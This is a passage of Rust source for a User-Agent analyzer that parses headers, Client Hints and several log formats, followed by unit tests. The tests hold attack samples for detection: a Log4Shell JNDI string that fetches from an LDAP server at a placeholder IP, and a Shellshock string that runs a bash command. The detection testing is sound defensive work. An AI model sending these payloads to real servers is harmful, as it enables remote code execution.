            "Linux" => i.device == "desktop" && !matches!(ua_os, "Windows" | "macOS" | "ChromeOS"),
            _ => true,
        };
        if !same && !ua_os.is_empty() {
            i.notes.push(format!(
                "Client Hints say {p} but the User-Agent says {ua_os}: one of them is spoofed, or an extension or privacy setting changed one."
            ));
        }
        if same || ua_os.is_empty() {
            let pv = h.platform_version.as_str();
            match p {
                "Windows" if !pv.is_empty() => {
                    let m = major(pv);
                    i.os = "Windows".into();
                    i.os_version = match m {
                        13.. => "11".into(),
                        1..=10 => "10".into(),
                        _ => "7, 8 or 8.1".into(),
                    };
                    i.notes.retain(|n| !n.starts_with("Windows 10 and 11"));
                    i.notes.push(format!(
                        "Windows version from Sec-CH-UA-Platform-Version {pv}."
                    ));
                }
                "macOS" if !pv.is_empty() => {
                    let v = pv.trim_end_matches(".0").to_string();
                    i.os = "macOS".into();
                    i.os_version = match macos_name(&v) {
                        Some(n) => format!("{v} ({n})"),
                        None => v,
                    };
                    i.notes
                        .retain(|n| !n.starts_with("Browsers report macOS 10.15.7"));
                    i.notes.push(format!(
                        "macOS version from Sec-CH-UA-Platform-Version {pv}."
                    ));
                }
                "Android" if !pv.is_empty() => {
                    i.os = "Android".into();
                    i.os_version = pv.trim_end_matches(".0").trim_end_matches(".0").to_string();
                }
                "Chrome OS" | "ChromeOS" => {
                    i.os = "ChromeOS".into();
                    if !pv.is_empty() {
                        i.os_version = pv.to_string();
                    }
                }
                _ if ua_os.is_empty() => {
                    i.os = p.to_string();
                    i.os_version = pv.to_string();
                }
                _ => {}
            }
        }
    }
    if !h.model.is_empty() {
        i.model = h.model.clone();
        if let Some((_, v)) = ANDROID_VENDORS.iter().find(|(p, _)| h.model.starts_with(p)) {
            i.vendor = (*v).into();
        }
    }
    if !h.arch.is_empty() {
        i.arch = match (h.arch.as_str(), h.bitness.as_str()) {
            ("x86", "64") => "x64".into(),
            ("arm", "64") => "ARM64".into(),
            (a, "") => a.to_string(),
            (a, b) => format!("{a} {b}-bit"),
        };
    }
    if let Some(m) = h.mobile
        && i.device != "bot"
    {
        if m && i.device == "desktop" {
            i.notes.push(
                "Sec-CH-UA-Mobile says mobile but the User-Agent looks like a desktop.".into(),
            );
        } else if m && i.device != "mobile" {
            i.device = "mobile".into();
        }
    }
}

// ---------------------------------------------------------------------------
// Input: headers, logs and plain lists.

/// What a line held.
enum Line {
    Ua(String),
    Hint(String, String),
    Skip,
}

/// A header line `Name: value`, if the line is one.
fn header(line: &str) -> Option<(String, &str)> {
    let (name, value) = line.split_once(':')?;
    if name.is_empty()
        || name.len() > 40
        || !name.chars().all(|c| c.is_ascii_alphanumeric() || c == '-')
    {
        return None;
    }
    if !name.chars().next().is_some_and(|c| c.is_ascii_alphabetic()) {
        return None;
    }
    Some((name.to_ascii_lowercase(), value.trim()))
}

/// Read a JSON string starting just after its opening quote.
fn json_string(s: &str) -> String {
    let mut out = String::new();
    let mut chars = s.chars();
    while let Some(c) = chars.next() {
        match c {
            '"' => break,
            '\\' => match chars.next() {
                Some('n') => out.push('\n'),
                Some('t') => out.push('\t'),
                Some('u') => {
                    let hex: String = chars.by_ref().take(4).collect();
                    if let Some(ch) = u32::from_str_radix(&hex, 16).ok().and_then(char::from_u32) {
                        out.push(ch);
                    }
                }
                Some(o) => out.push(o),
                None => break,
            },
            c => out.push(c),
        }
    }
    out
}

/// The quoted fields of a log line, honoring `\"` escapes.
fn quoted_fields(line: &str) -> Vec<String> {
    let mut out = Vec::new();
    let mut cur = String::new();
    let mut inside = false;
    let mut chars = line.chars();
    while let Some(c) = chars.next() {
        if !inside {
            if c == '"' {
                inside = true;
                cur.clear();
            }
        } else if c == '\\' {
            if let Some(n) = chars.next() {
                cur.push(n);
            }
        } else if c == '"' {
            inside = false;
            out.push(std::mem::take(&mut cur));
            if out.len() > 16 {
                break;
            }
        } else {
            cur.push(c);
        }
    }
    out
}

const UA_KEYS: &[&str] = &[
    "user_agent",
    "useragent",
    "user-agent",
    "http_user_agent",
    "http.user_agent",
    "agent",
    "ua",
    "cs(user-agent)",
];

/// Find `key":"value"` or `key="value"` for a User-Agent key.
fn keyed_value(line: &str) -> Option<String> {
    let lower = line.to_ascii_lowercase();
    for key in UA_KEYS {
        let mut from = 0;
        while let Some(p) = lower[from..].find(key) {
            let at = from + p;
            from = at + key.len();
            let before = lower[..at].chars().next_back();
            if before.is_some_and(|c| c.is_ascii_alphanumeric() || c == '_') {
                continue;
            }
            let mut rest = &line[at + key.len()..];
            rest = rest.strip_prefix('"').unwrap_or(rest);
            let rest = rest.trim_start();
            let Some(rest) = rest.strip_prefix(':').or_else(|| rest.strip_prefix('=')) else {
                continue;
            };
            let rest = rest.trim_start();
            if let Some(q) = rest.strip_prefix('"') {
                return Some(json_string(q));
            }
        }
    }
    None
}

/// A known User-Agent start, for IIS logs that write spaces as `+`.
fn looks_like_ua(s: &str) -> bool {
    let l = s.to_ascii_lowercase();
    [
        "mozilla/",
        "opera/",
        "curl/",
        "wget/",
        "python-",
        "go-http-client",
        "okhttp",
        "java/",
        "dalvik/",
        "googlebot",
    ]
    .iter()
    .any(|p| l.starts_with(p))
}

fn classify_line(raw: &str) -> (Line, &'static str) {
    let line = raw.trim();
    if line.is_empty() || line.starts_with('#') {
        return (Line::Skip, "");
    }
    // HTTP request line.
    let mut words = line.split(' ');
    if let (Some(m), Some(_), Some(h)) = (words.next(), words.next(), words.next())
        && m.len() <= 7
        && m.chars().all(|c| c.is_ascii_uppercase())
        && h.starts_with("HTTP/")
    {
        return (Line::Skip, "headers");
    }
    // Header line.
    if let Some((name, value)) = header(line) {
        if name == "user-agent" {
            return (Line::Ua(value.to_string()), "headers");
        }
        if name.starts_with("sec-ch-ua") {
            return (Line::Hint(name, value.to_string()), "headers");
        }
        if !value.is_empty() && !line.contains('"') {
            return (Line::Skip, "headers");
        }
    }
    // JSON or key=value logs.
    if line.contains('"')
        && let Some(v) = keyed_value(line)
    {
        return (Line::Ua(v), "structured log");
    }
    // Combined log format: "request" status bytes "referer" "user-agent" ...
    let q = quoted_fields(line);
    if q.len() >= 3 {
        let req = &q[0];
        let looks_req = req == "-"
            || req.split(' ').next().is_some_and(|m| {
                !m.is_empty() && m.len() <= 7 && m.chars().all(|c| c.is_ascii_uppercase())
            });
        if looks_req {
            return (Line::Ua(q[2].clone()), "web server log");
        }
    }
    // IIS W3C logs: space separated, the User-Agent with + for spaces.
    let fields: Vec<&str> = line.split_whitespace().collect();
    if fields.len() >= 8
        && let Some(f) = fields.iter().find(|f| looks_like_ua(f))
    {
        return (Line::Ua(f.replace('+', " ")), "IIS log");
    }
    // A plain User-Agent, maybe quoted.
    let s = line
        .strip_prefix('"')
        .and_then(|s| s.strip_suffix('"'))
        .unwrap_or(line);
    (Line::Ua(s.to_string()), "list")
}

/// Cut `s` to at most `max` bytes on a character boundary.
fn cut(s: &str, max: usize) -> &str {
    if s.len() <= max {
        return s;
    }
    let mut end = max;
    while !s.is_char_boundary(end) {
        end -= 1;
    }
    &s[..end]
}

/// Read pasted text and parse every User-Agent in it.
pub fn analyze(text: &str) -> Analysis {
    let mut a = Analysis::default();
    if text.len() > MAX_INPUT {
        a.error = Some(format!(
            "Input is {} MB; the limit is 5 MB.",
            text.len() / (1024 * 1024)
        ));
        return a;
    }
    let mut hints = Hints::default();
    let mut index: HashMap<String, usize> = HashMap::new();
    let mut sources: HashMap<&'static str, usize> = HashMap::new();
    for (n, raw) in text.lines().enumerate() {
        let (kind, source) = classify_line(raw);
        match kind {
            Line::Skip => {
                if !raw.trim().is_empty() {
                    a.skipped += 1;
                }
                if !source.is_empty() {
                    *sources.entry(source).or_default() += 1;
                }
            }
            Line::Hint(name, value) => {
                add_hint(&mut hints, &name, &value);
                *sources.entry(source).or_default() += 1;
            }
            Line::Ua(ua) => {
                *sources.entry(source).or_default() += 1;
                let was_cut = ua.len() > MAX_UA;
                let ua = cut(ua.trim(), MAX_UA).to_string();
                a.requests += 1;
                if let Some(&e) = index.get(&ua) {
                    a.entries[e].count += 1;
                    continue;
                }
                if a.entries.len() >= MAX_DISTINCT {
                    a.truncated = true;
                    continue;
                }
                index.insert(ua.clone(), a.entries.len());
                let mut info = parse(&ua);
                if was_cut {
                    info.notes.push(format!(
                        "Longer than {MAX_UA} bytes; only the start was parsed."
                    ));
                }
                a.entries.push(Entry {
                    ua,
                    count: 1,
                    line: n + 1,
                    cut: was_cut,
                    info,
                });
            }
        }
    }
    a.source = sources
        .iter()
        .max_by_key(|(k, v)| (**v, **k))
        .map(|(k, _)| (*k).to_string())
        .unwrap_or_default();
    if !hints.is_empty() {
        if a.entries.len() == 1 {
            apply_hints(&mut a.entries[0].info, &hints);
        } else if a.entries.is_empty() {
            let mut info = UaInfo {
                category: cat::BROWSER.into(),
                device: "unknown".into(),
                ..UaInfo::default()
            };
            apply_hints(&mut info, &hints);
            info.notes
                .push("Parsed from Client Hints only; no User-Agent header was pasted.".into());
            a.entries.push(Entry {
                ua: "(Client Hints only)".into(),
                count: 1,
                line: 1,
                cut: false,
                info,
            });
        } else {
            a.notes.push("Client Hints were pasted with several User-Agents, so they were not applied. Paste one request's headers to use them.".into());
        }
        a.hints = Some(hints);
    }
    a.entries
        .sort_by(|x, y| y.count.cmp(&x.count).then(x.line.cmp(&y.line)));
    if a.truncated {
        a.notes.push(format!("Stopped collecting new User-Agents at {MAX_DISTINCT}; repeats of those were still counted."));
    }
    a
}

#[cfg(test)]
mod tests {
    use super::*;

    const CHROME_WIN: &str = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36";
    const SAFARI_IPHONE: &str = "Mozilla/5.0 (iPhone; CPU iPhone OS 17_4 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Mobile/15E148 Safari/604.1";

    #[test]
    fn chrome_on_windows() {
        let i = parse(CHROME_WIN);
        assert_eq!(i.browser, "Chrome");
        assert_eq!(i.browser_version, "131.0.0.0");
        assert_eq!(i.engine, "Blink");
        assert_eq!(i.os, "Windows");
        assert_eq!(i.os_version, "10 or 11");
        assert_eq!(i.arch, "x64");
        assert_eq!(i.device, "desktop");
        assert_eq!(i.category, "browser");
        assert!(!i.flagged);
        assert!(i.notes.iter().any(|n| n.contains("reduced User-Agent")));
        assert!(i.notes.iter().any(|n| n.contains("Windows 10 and 11")));
    }

    #[test]
    fn edge_firefox_safari() {
        let e = parse(
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36 Edg/131.0.2903.86",
        );
        assert_eq!(
            (e.browser.as_str(), e.browser_version.as_str()),
            ("Microsoft Edge", "131.0.2903.86")
        );
        let f =
            parse("Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:133.0) Gecko/20100101 Firefox/133.0");
        assert_eq!(
            (f.browser.as_str(), f.engine.as_str(), f.os.as_str()),
            ("Firefox", "Gecko", "Ubuntu")
        );
        assert_eq!(f.device, "desktop");
        let s = parse(
            "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.2 Safari/605.1.15",
        );
        assert_eq!(
            (
                s.browser.as_str(),
                s.browser_version.as_str(),
                s.engine.as_str()
            ),
            ("Safari", "18.2", "WebKit")
        );
        assert_eq!(s.os_version, "10.15.7 (Catalina)");
        assert!(s.notes.iter().any(|n| n.contains("10.15.7")));
        assert!(s.notes.iter().any(|n| n.contains("iPads")));
    }

    #[test]
    fn iphone_and_ipad() {
        let i = parse(SAFARI_IPHONE);
        assert_eq!(
            (i.browser.as_str(), i.os.as_str(), i.os_version.as_str()),
            ("Mobile Safari", "iOS", "17.4")
        );
        assert_eq!(
            (i.device.as_str(), i.vendor.as_str(), i.model.as_str()),
            ("mobile", "Apple", "iPhone")
        );
        let p = parse(
            "Mozilla/5.0 (iPad; CPU OS 16_6 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) CriOS/120.0.6099.119 Mobile/15E148 Safari/604.1",
        );
        assert_eq!(
            (p.browser.as_str(), p.os.as_str(), p.device.as_str()),
            ("Chrome", "iPadOS", "tablet")
        );
        assert_eq!(p.engine, "WebKit");
        assert!(p.notes.iter().any(|n| n.contains("Apple's WebKit")));
    }

    #[test]
    fn android_models() {
        let i = parse(
            "Mozilla/5.0 (Linux; Android 14; SM-S918B Build/UP1A.231005.007) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.6099.144 Mobile Safari/537.36",
        );
        assert_eq!((i.os.as_str(), i.os_version.as_str()), ("Android", "14"));
        assert_eq!(
            (i.vendor.as_str(), i.model.as_str(), i.device.as_str()),
            ("Samsung", "SM-S918B", "mobile")
        );
        let r = parse(
            "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Mobile Safari/537.36",
        );
        assert!(r.model.is_empty());
        assert!(
            r.notes
                .iter()
                .any(|n| n.contains("always 10 and the model K"))
        );
        let t = parse(
            "Mozilla/5.0 (Linux; Android 13; Pixel Tablet) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
        );
        assert_eq!((t.vendor.as_str(), t.device.as_str()), ("Google", "tablet"));
        let wv = parse(
            "Mozilla/5.0 (Linux; Android 13; Pixel 7 Build/TQ3A.230901.001; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/120.0.6099.230 Mobile Safari/537.36",
        );
        assert_eq!(
            (wv.browser.as_str(), wv.category.as_str()),
            ("Android WebView", "app")
        );
        let sam = parse(
            "Mozilla/5.0 (Linux; Android 13; SAMSUNG SM-A536B) AppleWebKit/537.36 (KHTML, like Gecko) SamsungBrowser/23.0 Chrome/115.0.0.0 Mobile Safari/537.36",
        );
        assert_eq!(sam.browser, "Samsung Internet");
        assert_eq!(sam.vendor, "Samsung");
    }

    #[test]
    fn crawlers_and_verification() {
        let g = parse("Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)");
        assert_eq!(
            (
                g.category.as_str(),
                g.agent.as_str(),
                g.agent_version.as_str()
            ),
            ("search", "Googlebot", "2.1")
        );
        assert_eq!(g.device, "bot");
        assert!(g.notes.iter().any(|n| n.contains("googlebot.com")));
        let gs = parse(
            "Mozilla/5.0 (Linux; Android 6.0.1; Nexus 5X Build/MMB29P) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.6778.85 Mobile Safari/537.36 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)",
        );
        assert_eq!(
            (gs.category.as_str(), gs.device.as_str(), gs.os.as_str()),
            ("search", "bot", "Android")
        );
        let ai = parse(
            "Mozilla/5.0 AppleWebKit/537.36 (KHTML, like Gecko; compatible; ClaudeBot/1.0; +claudebot@anthropic.com)",
        );
        assert_eq!(
            (ai.category.as_str(), ai.agent.as_str()),
            ("ai", "ClaudeBot (Anthropic)")
        );
        let gpt = parse(
            "Mozilla/5.0 AppleWebKit/537.36 (KHTML, like Gecko); compatible; GPTBot/1.2; +https://openai.com/gptbot",
        );
        assert_eq!(gpt.category, "ai");
        let fb = parse("facebookexternalhit/1.1 (+http://www.facebook.com/externalhit_uatext.php)");
        assert_eq!(fb.category, "preview");
        let other = parse("Mozilla/5.0 (compatible; FooCrawler/3.1; +https://example.com/bot)");
        assert_eq!(
            (
                other.category.as_str(),
                other.agent.as_str(),
                other.agent_version.as_str()
            ),
            ("bot", "FooCrawler", "3.1")
        );
    }

    #[test]
    fn tools_and_libraries() {
        for (ua, name, cat_) in [
            ("curl/8.4.0", "curl", "library"),
            ("Wget/1.21.4", "Wget", "library"),
            ("python-requests/2.31.0", "Python requests", "library"),
            ("Go-http-client/1.1", "Go net/http", "library"),
            ("okhttp/4.12.0", "OkHttp", "library"),
            ("Java/17.0.2", "Java", "library"),
            (
                "Mozilla/5.0 (Windows NT; Windows NT 10.0; en-US) WindowsPowerShell/5.1.19041.3803",
                "Windows PowerShell",
                "library",
            ),
            ("PostmanRuntime/7.36.0", "Postman", "library"),
            (
                "ELB-HealthChecker/2.0",
                "AWS ELB health check",
                "monitoring",
            ),
            ("kube-probe/1.29", "Kubernetes probe", "monitoring"),
            (
                "Microsoft-CryptoAPI/10.0",
                "Windows CryptoAPI (CRL or certificate fetch)",
                "system",
            ),
        ] {
            let i = parse(ua);
            assert_eq!(
                (i.agent.as_str(), i.category.as_str()),
                (name, cat_),
                "{ua}"
            );
            assert!(!i.flagged, "{ua}");
        }
        assert_eq!(parse("curl/8.4.0").agent_version, "8.4.0");
        assert_eq!(parse("Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) HeadlessChrome/120.0.0.0 Safari/537.36").category, "headless");
    }

    #[test]
    fn scanners_are_flagged() {
        for (ua, name) in [
            (
                "Mozilla/5.0 (compatible; Nmap Scripting Engine; https://nmap.org/book/nse.html)",
                "Nmap Scripting Engine",
            ),
            (
                "masscan/1.3 (https://github.com/robertdavidgraham/masscan)",
                "Masscan",
            ),
            (
                "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Nuclei - Open-source project (github.com/projectdiscovery/nuclei)",
                "Nuclei",
            ),
            ("sqlmap/1.7.2#stable (https://sqlmap.org)", "sqlmap"),
            (
                "Mozilla/5.00 (Nikto/2.5.0) (Evasions:None) (Test:000001)",
                "Nikto",
            ),
            ("Mozilla/5.0 zgrab/0.x", "ZGrab"),
            (
                "WPScan v3.8.25 (https://wpscan.com/wordpress-security-scanner)",
                "WPScan",
            ),
            ("Fuzz Faster U Fool v2.1.0-dev", "ffuf"),
            ("gobuster/3.6", "Gobuster"),
            (
                "Mozilla/5.0 (compatible; CensysInspect/1.1; +https://about.censys.io/)",
                "Censys",
            ),
        ] {
            let i = parse(ua);
            assert_eq!(i.category, "scanner", "{ua}");
            assert_eq!(i.agent, name, "{ua}");
            assert!(i.flagged, "{ua}");
            assert_eq!(i.device, "bot");
        }
        assert_eq!(
            parse("sqlmap/1.7.2#stable (https://sqlmap.org)").agent_version,
            "1.7.2"
        );
    }

    #[test]
    fn payloads() {
        let i = parse("${jndi:ldap://198.51.100.7:1389/a}");
        assert_eq!(i.category, "attack");
        assert!(i.flagged);
        assert!(i.notes[0].contains("Log4Shell"));
        let s = parse("() { :; }; /bin/bash -c 'id'");
        assert!(s.notes[0].contains("Shellshock") && s.notes[0].contains("command injection"));
    }

    #[test]
    fn oddities_found() {
        let w = parse(
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Safari/605.1.15",
        );
        assert!(w.notes.iter().any(|n| n.contains("Safari for Windows")));
        let old = parse(
            "Mozilla/5.0 (Windows NT 6.1; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/79.0.3945.130 Safari/537.36",
        );
        assert_eq!(old.os_version, "7");
        assert!(old.notes.iter().any(|n| n.contains("before 2023")));
        assert!(old.notes.iter().any(|n| n.contains("out of support")));
        let ie = parse("Mozilla/5.0 (Windows NT 10.0; WOW64; Trident/7.0; rv:11.0) like Gecko");
        assert_eq!(
            (
                ie.browser.as_str(),
                ie.browser_version.as_str(),
                ie.engine.as_str()
            ),
            ("Internet Explorer", "11.0", "Trident")
        );
        assert!(ie.notes.iter().any(|n| n.contains("WOW64")));
        let bare = parse("Mozilla/5.0");
        assert_eq!(bare.category, "bot");
        let empty = parse("-");
        assert!(empty.notes[0].contains("Empty"));
        let ios26 = parse(
            "Mozilla/5.0 (iPhone; CPU iPhone OS 18_6 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/26.0 Mobile/15E148 Safari/604.1",
        );
        assert!(ios26.notes.iter().any(|n| n.contains("iOS 26")));
        let cubot = parse(
            "Mozilla/5.0 (Linux; Android 11; CUBOT X30) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Mobile Safari/537.36",
        );
        assert_eq!(cubot.category, "browser");
    }

    #[test]
    fn other_platforms() {
        let x = parse(
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64; Xbox; Xbox Series X) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36 Edge/20.02",
        );
        assert_eq!(
            (x.device.as_str(), x.model.as_str()),
            ("console", "Xbox Series X|S")
        );
        let tv = parse(
            "Mozilla/5.0 (SMART-TV; LINUX; Tizen 6.0) AppleWebKit/537.36 (KHTML, like Gecko) 76.0.3809.146/6.0 TV Safari/537.36",
        );
        assert_eq!((tv.os.as_str(), tv.device.as_str()), ("Tizen", "tv"));
        let cros = parse(
            "Mozilla/5.0 (X11; CrOS x86_64 14541.0.0) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
        );
        assert_eq!(
            (
                cros.os.as_str(),
                cros.os_version.as_str(),
                cros.device.as_str()
            ),
            ("ChromeOS", "14541.0.0", "desktop")
        );
        let fbapp = parse(
            "Mozilla/5.0 (iPhone; CPU iPhone OS 17_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Mobile/15E148 [FBAN/FBIOS;FBAV/444.0.0.38.112;FBBV/123]",
        );
        assert_eq!(
            (fbapp.browser.as_str(), fbapp.category.as_str()),
            ("Facebook in-app", "app")
        );
        let cf = parse("MyApp/2.3 CFNetwork/1490.0.4 Darwin/23.2.0");
        assert_eq!(cf.category, "app");
    }

    #[test]
    fn client_hints_resolve_windows_11() {
        let text = format!(
            "GET / HTTP/1.1\nHost: www.example.com\nUser-Agent: {CHROME_WIN}\nSec-CH-UA: \"Google Chrome\";v=\"131\", \"Chromium\";v=\"131\", \"Not_A Brand\";v=\"24\"\nSec-CH-UA-Platform: \"Windows\"\nSec-CH-UA-Platform-Version: \"15.0.0\"\nSec-CH-UA-Mobile: ?0\nAccept: text/html\n"
        );
        let a = analyze(&text);
        assert_eq!(a.entries.len(), 1);
        assert_eq!(a.source, "headers");
        let i = &a.entries[0].info;
        assert_eq!(i.os_version, "11");
        assert!(!i.notes.iter().any(|n| n.starts_with("Windows 10 and 11")));
        let h = a.hints.unwrap();
        assert_eq!(h.brands.len(), 2);
        assert_eq!(a.skipped, 3);
    }

    #[test]
    fn client_hints_mismatch_and_macos() {
        let mac = "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36";
        let a = analyze(&format!(
            "User-Agent: {mac}\nSec-CH-UA-Platform: \"macOS\"\nSec-CH-UA-Platform-Version: \"15.1.0\""
        ));
        assert_eq!(a.entries[0].info.os_version, "15.1 (Sequoia)");
        let b = analyze(&format!(
            "User-Agent: {mac}\nSec-CH-UA-Platform: \"Windows\""
        ));
        assert!(
            b.entries[0]
                .info
                .notes
                .iter()
                .any(|n| n.contains("Client Hints say Windows"))
        );
        let only = analyze(
            "sec-ch-ua: \"Microsoft Edge\";v=\"131\", \"Chromium\";v=\"131\"\nsec-ch-ua-platform: \"Android\"\nsec-ch-ua-platform-version: \"14.0.0\"\nsec-ch-ua-model: \"Pixel 8\"\nsec-ch-ua-mobile: ?1",
        );
        let i = &only.entries[0].info;
        assert_eq!(
            (i.browser.as_str(), i.os.as_str(), i.os_version.as_str()),
            ("Microsoft Edge", "Android", "14")
        );
        assert_eq!(
            (i.vendor.as_str(), i.model.as_str(), i.device.as_str()),
            ("Google", "Pixel 8", "mobile")
        );
    }

    #[test]
    fn web_logs() {
        let log = format!(
            "203.0.113.5 - - [21/Dec/2026:10:00:00 +0000] \"GET / HTTP/1.1\" 200 512 \"-\" \"{CHROME_WIN}\"\n\
             203.0.113.6 - - [21/Dec/2026:10:00:01 +0000] \"GET /wp-login.php HTTP/1.1\" 404 0 \"-\" \"curl/8.4.0\"\n\
             203.0.113.5 - - [21/Dec/2026:10:00:02 +0000] \"GET /a HTTP/1.1\" 200 512 \"https://example.com/\" \"{CHROME_WIN}\" \"198.51.100.9\"\n\
             198.51.100.4 - - [21/Dec/2026:10:00:03 +0000] \"GET / HTTP/1.1\" 400 0 \"-\" \"${{jndi:ldap://198.51.100.4/x}}\"\n"
        );
        let a = analyze(&log);
        assert_eq!(a.source, "web server log");
        assert_eq!(a.requests, 4);
        assert_eq!(a.entries.len(), 3);
        assert_eq!(a.entries[0].count, 2);
        assert_eq!(a.entries[0].info.browser, "Chrome");
        assert!(a.entries.iter().any(|e| e.info.category == "attack"));
    }

    #[test]
    fn structured_and_iis_logs() {
        let json = r#"{"ts":"2026-12-21T10:00:00Z","src":"203.0.113.5","user_agent":"Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)","status":200}"#;
        let a = analyze(json);
        assert_eq!(a.entries[0].info.agent, "Googlebot");
        let kv = r#"date=2026-12-21 srcip=203.0.113.5 agent="curl/8.4.0" status=200"#;
        assert_eq!(analyze(kv).entries[0].info.agent, "curl");
        let esc = r#"{"userAgent":"python-requests/2.31.0 \"quoted\""}"#;
        assert_eq!(
            analyze(esc).entries[0].ua,
            "python-requests/2.31.0 \"quoted\""
        );
        let iis = "#Fields: date time s-ip cs-method cs-uri-stem cs-uri-query s-port cs-username c-ip cs(User-Agent) sc-status\n2026-12-21 10:00:00 192.0.2.10 GET / - 443 - 203.0.113.5 Mozilla/5.0+(Windows+NT+10.0;+Win64;+x64)+AppleWebKit/537.36 200";
        let b = analyze(iis);
        assert_eq!(b.source, "IIS log");
        assert_eq!(
            b.entries[0].ua,
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"
        );
        assert_eq!(b.entries[0].info.os, "Windows");
    }

    #[test]
    fn limits_hold() {
        let long = format!("Mozilla/5.0 {}", "A".repeat(10_000));
        let a = analyze(&long);
        assert!(a.entries[0].cut);
        assert!(a.entries[0].ua.len() <= MAX_UA);
        let big = "x".repeat(MAX_INPUT + 1);
        assert!(analyze(&big).error.is_some());
        let many: String = (0..MAX_DISTINCT + 5)
            .map(|n| format!("tool{n}/1.0\n"))
            .collect();
        let m = analyze(&many);
        assert!(m.truncated);
        assert_eq!(m.entries.len(), MAX_DISTINCT);
        // Multi-byte text cut on a boundary, and junk never panics.
        let multi = "é".repeat(5000);
        assert!(analyze(&multi).entries[0].ua.len() <= MAX_UA);
        for junk in [
            "\"",
            "\"\"\"",
            "a:\"",
            "{\"user_agent\":\"\\u12",
            "Android ;;;)",
            "Mac OS X _",
            "Windows NT ",
            "sec-ch-ua: ,,,;",
        ] {
            let _ = analyze(junk);
        }
    }
}
